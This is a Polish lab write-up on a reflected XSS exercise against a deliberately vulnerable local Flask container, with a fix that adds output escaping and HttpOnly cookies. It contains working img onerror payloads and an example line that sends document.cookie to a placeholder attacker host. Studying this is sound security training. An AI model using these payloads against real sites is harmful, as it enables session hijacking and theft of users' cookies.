# Zadanie 8.1 — Reflected XSS (Flask, POST) + kradzież cookie (CWE-79)

> **Cel:** wykonać reflected XSS na serwerze Flask przyjmującym dane POST,
> wyświetlić zawartość `document.cookie` (pokazać ryzyko kradzieży sesji),
> a następnie podejrzeć kod serwera i pokazać poprawkę.

| | |
|---|---|
| **Aplikacja** | `docker.io/mazurkatarzyna/xss-example-server-1` → `http://127.0.0.1:9901` |
| **Podatny parametr** | `user_input` (POST, formularz) |
| **Typ** | Reflected XSS (CWE-79), kontekst `inHTML` (`<div>`) |
| **Dodatkowy błąd** | cookie `session_id` ustawiane **bez `HttpOnly`** → czytelne z JS |

## a+b) Uruchomienie
Obraz nie startuje aplikacji sam — trzeba odpalić `app.py` ręcznie:
```bash
sudo docker run -dit -p 9901:9901 --name xss1 docker.io/mazurkatarzyna/xss-example-server-1
sudo docker exec -d xss1 python3 app.py
curl -s http://127.0.0.1:9901/ | head
```
Strona: formularz `POST /` z polem `name="user_input"`, odbijane w `<div>{user_input}</div>`.

## Potwierdzenie odbicia (POST)
```bash
curl -s -X POST http://127.0.0.1:9901/ -d "user_input=<img src=x onerror=alert(1)>" | grep -A1 "Twoje dane"
# <div><img src=x onerror=alert(1)></div> <!-- Niebezpieczne: bez sanitacji -->
```
Surowy tag trafia do HTML — brak kodowania.

## c) Wyświetlenie zawartości `Cookie`
Kroki w **przeglądarce** (`document.cookie` to obiekt klienta, nie curl):
1. Otworzyć `http://127.0.0.1:9901/`.
2. **F12 → Console**, ustawić testowe ciasteczko:
   ```js
   document.cookie = "sesja=TAJNY_TOKEN_123"
   ```
3. W polu formularza wkleić payload i wysłać:
   ```html
   <img src=x onerror="alert('Cookie: '+document.cookie)">
   ```
4. Alert pokazuje ciasteczka, m.in. **`session_id=...`**, `XSRF-TOKEN=...`,
   `sesja=TAJNY_TOKEN_123`.

![alert z document.cookie — session_id i inne ciasteczka](screeny/01_cookie_alert.png)

**Wniosek:** XSS odczytuje ciasteczka hosta → przejęcie sesji (session hijacking).
W realnym ataku zamiast `alert` byłaby eksfiltracja:
```html
<img src=x onerror="fetch('http://ATAKUJACY/?c='+document.cookie)">
```
> Ciasteczka są wspólne dla całego hosta `127.0.0.1` (nie per-port), dlatego w
> alercie widać też cookie innych aplikacji z tego hosta (`wp-settings`,
> `filemanager`). XSS na jednej apce potrafi okraść sesję z innej na tej samej domenie.

## d) Analiza kodu i poprawka
Kod (`app.py`) — podatny fragment:
```python
user_input = request.form.get("user_input", "")
response = make_response(f"""
    ...
    <div>{user_input}</div>   <!-- surowy input w f-stringu = XSS -->
    ...
""")
response.set_cookie('session_id', random_cookie_value)   # brak HttpOnly = JS czyta cookie
```

**Dwa błędy, dwie poprawki:**

1. **Escapowanie wyjścia** (naprawia samo XSS):
   ```python
   from markupsafe import escape
   ...
   <div>{escape(user_input)}</div>
   ```
   `escape()` zamienia `< > " ' &` na encje, więc `<img onerror>` staje się
   nieszkodliwym tekstem `&lt;img onerror&gt;`.

   Poprawnie „po flaskowemu" — szablon Jinja2 z autoescapingiem:
   ```python
   from flask import render_template_string
   return render_template_string("...<div>{{ user_input }}</div>...", user_input=user_input)
   ```

2. **Flaga `HttpOnly` na cookie** (ogranicza skutki ewentualnego XSS — JS nie
   odczyta ciasteczka sesji):
   ```python
   response.set_cookie('session_id', random_cookie_value, httponly=True, samesite='Lax')
   ```

## d) Weryfikacja poprawki (przed/po)
Poprawiony kod: [`app_fixed.py`](app_fixed.py). Podmiana w kontenerze i test:
```bash
APP_PATH=$(sudo docker exec xss1 bash -c 'find / -name app.py 2>/dev/null | grep -v site-packages | head -1')
# -> /app/app.py
sudo docker cp app_fixed.py xss1:"$APP_PATH"
# Flask debug=True auto-przeladowal plik (pkill w obrazie nie ma, ale nie bylo potrzebne)
```
Dowód:
```bash
# 1) escapowanie - payload jest teraz tekstem, nie tagiem:
curl -s -X POST http://127.0.0.1:9901/ -d "user_input=<img src=x onerror=alert(1)>" | grep -A1 "Twoje dane"
# <div>&lt;img src=x onerror=alert(1)&gt;</div> <!-- Bezpieczne: output encoding -->

# 2) HttpOnly na cookie:
curl -s -i http://127.0.0.1:9901/ | grep -i set-cookie
# Set-Cookie: session_id=...; HttpOnly; Path=/; SameSite=Lax
```

| | Przed | Po |
|---|-------|-----|
| Odbicie payloadu | `<img src=x onerror=alert(1)>` (wykonywalny) | `&lt;img...&gt;` (tekst) |
| Cookie | `session_id=...` (czytelne z JS) | `session_id=...; HttpOnly; SameSite=Lax` |

![Po poprawce: payload zakodowany, brak alertu](screeny/02_fix_no_alert.png)

## Na czym polega błąd
Dane użytkownika (`user_input`) są sklejane wprost do HTML bez kodowania
wyjścia, a dodatkowo ciasteczko sesji nie ma `HttpOnly` — więc skuteczny XSS
może je odczytać i przejąć sesję.

## Jak naprawić (podsumowanie)
- Kodowanie wyjścia zależne od kontekstu / autoescaping Jinja2 (`{{ }}`).
- `HttpOnly` + `Secure` + `SameSite` na ciasteczkach sesyjnych.
- `Content-Security-Policy` jako dodatkowa warstwa obrony.
- Wyłączyć `debug=True` w produkcji.
